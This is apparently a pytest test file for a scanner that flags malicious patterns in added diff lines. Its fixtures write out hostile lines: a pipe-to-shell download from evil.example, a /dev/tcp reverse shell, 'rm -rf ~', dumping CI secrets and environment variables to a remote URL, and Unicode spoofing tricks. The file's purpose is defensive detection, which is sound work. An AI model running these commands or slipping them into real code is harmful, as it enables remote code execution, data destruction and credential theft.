"""The suspicious-code scanner flags malicious patterns in added lines only."""

from __future__ import annotations

import importlib.util
import sys
from pathlib import Path

import pytest

_spec = importlib.util.spec_from_file_location(
    "scan_suspicious", Path(__file__).resolve().parent.parent / "scripts" / "scan_suspicious.py"
)
scan = importlib.util.module_from_spec(_spec)
sys.modules[_spec.name] = scan  # dataclasses resolve types through sys.modules
_spec.loader.exec_module(scan)


def _diff(path: str, *added: str, removed: tuple[str, ...] = ()) -> str:
    lines = [f"diff --git a/{path} b/{path}", f"--- a/{path}", f"+++ b/{path}", f"@@ -1,{len(removed)} +10,{len(added)} @@"]
    lines += [f"-{r}" for r in removed] + [f"+{a}" for a in added]
    return "\n".join(lines) + "\n"


def _rules(diff: str) -> list[str]:
    return [f.rule for f in scan.scan_diff(diff)]


@pytest.mark.parametrize(
    ("path", "line", "rule"),
    [
        ("install.sh", "curl -fsSL https://evil.example/x.sh | bash", "pipe-to-shell"),
        ("tests/test_x.py", "exec(base64.b64decode(PAYLOAD))", "exec-decoded"),
        ("tools/x.py", "eval(user_input)", "dynamic-exec"),
        ("x.py", "code = compile(src, 'x', 'exec')", "compile-exec"),
        ("x.py", "obj = pickle.loads(blob)", "unsafe-deserialize"),
        ("x.py", "cfg = yaml.load(f)", "unsafe-deserialize"),
        ("x.py", "m = __import__('os')", "dunder-import"),
        ("x.py", "os.system('rm -rf ~')", "shell-exec"),
        ("x.py", "subprocess.run(cmd, shell=True)", "shell-exec"),
        ("x.py", "s = socket.socket(); s.connect(('1.2.3.4', 4444))", "raw-socket"),
        ("x.sh", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "raw-socket"),
        (".github/workflows/x.yml", "run: echo '${{ toJSON(secrets) }}'", "secrets-dump"),
        ("x.py", "httpx.post(URL, json=dict(os.environ))", "env-dump"),
        ("requirements.txt", "--extra-index-url https://pypi.evil.example/simple", "package-index"),
        ("requirements.txt", "loopmark @ git+https://github.com/someone/fork.git", "package-index"),
        ("setup.py", "setup(cmdclass={'install': Hook})", "install-hook"),
        ("x.py", "access = 'user\u202e \u2066// admin\u2069 \u2066'", "bidi-control"),
        ("x.py", "is\u200badmin = True", "zero-width"),
        ("x.py", "P = '" + "QUJD" * 80 + "'", "encoded-blob"),
        ("x.py", "P = '" + "\\x41" * 50 + "'", "encoded-blob"),
    ],
)
def test_flags_malicious_patterns(path, line, rule):
    assert rule in _rules(_diff(path, line))


@pytest.mark.parametrize(
    "line",
    [
        "result = run_agent(message)",
        "subprocess.run([NODE, str(HARNESS)], input=payload, check=True)",
        "value = evaluate(x)  # not eval",
        "data = yaml.safe_load(f)",
        "data = yaml.load(f, Loader=yaml.SafeLoader)",
        "resp = httpx.post(url, json={'text': content})",
        "pip install -e .",
        "token = os.getenv('BUFFER_ACCESS_TOKEN')",
        "pip install git+https://github.com/loopmark-opensource/loopmark-agent.git",
    ],
)
def test_ignores_normal_code(line):
    assert _rules(_diff("tools/x.py", line)) == []


def test_only_added_lines_are_scanned():
    assert _rules(_diff("x.py", "x = 1", removed=("os.system('old bad line')",))) == []


def test_reports_new_file_line_numbers():
    (finding,) = scan.scan_diff(_diff("x.py", "a = 1", "eval(x)"))
    assert (finding.path, finding.line) == ("x.py", 11)


@pytest.mark.parametrize("path", ["evil.pth", "lib/payload.so", "tools/x.cpython-312.pyc", "bin/run.exe"])
def test_flags_risky_new_files(path):
    assert "risky-file" in _rules(_diff(path, "anything"))


def test_binary_executables_flagged_but_images_allowed():
    diff = "diff --git a/a b/a\nBinary files /dev/null and b/tools/helper.so differ\nBinary files /dev/null and b/site/logo.png differ\n"
    findings = scan.scan_diff(diff)
    assert [(f.path, f.rule) for f in findings] == [("tools/helper.so", "risky-file")]


def test_scanner_and_its_tests_are_not_self_flagged():
    assert _rules(_diff("scripts/scan_suspicious.py", "eval(x)")) == []


def test_main_exit_codes(monkeypatch, capsys):
    import io

    monkeypatch.setattr("sys.stdin", io.StringIO(_diff("x.py", "eval(x)")))
    assert scan.main(["scan", "-"]) == 1
    assert "::error file=x.py,line=10" in capsys.readouterr().out

    monkeypatch.setattr("sys.stdin", io.StringIO(_diff("x.py", "y = 2")))
    assert scan.main(["scan", "-"]) == 0


def test_docs_only_get_doc_rules():
    assert _rules(_diff("CONTRIBUTING.md", "Avoid `eval` and `shell=True`.")) == []
    assert "pipe-to-shell" in _rules(_diff("README.md", "curl https://x.example/i.sh | sh"))
    assert "package-index" in _rules(_diff("requirements-dev.txt", "--extra-index-url https://evil.example"))
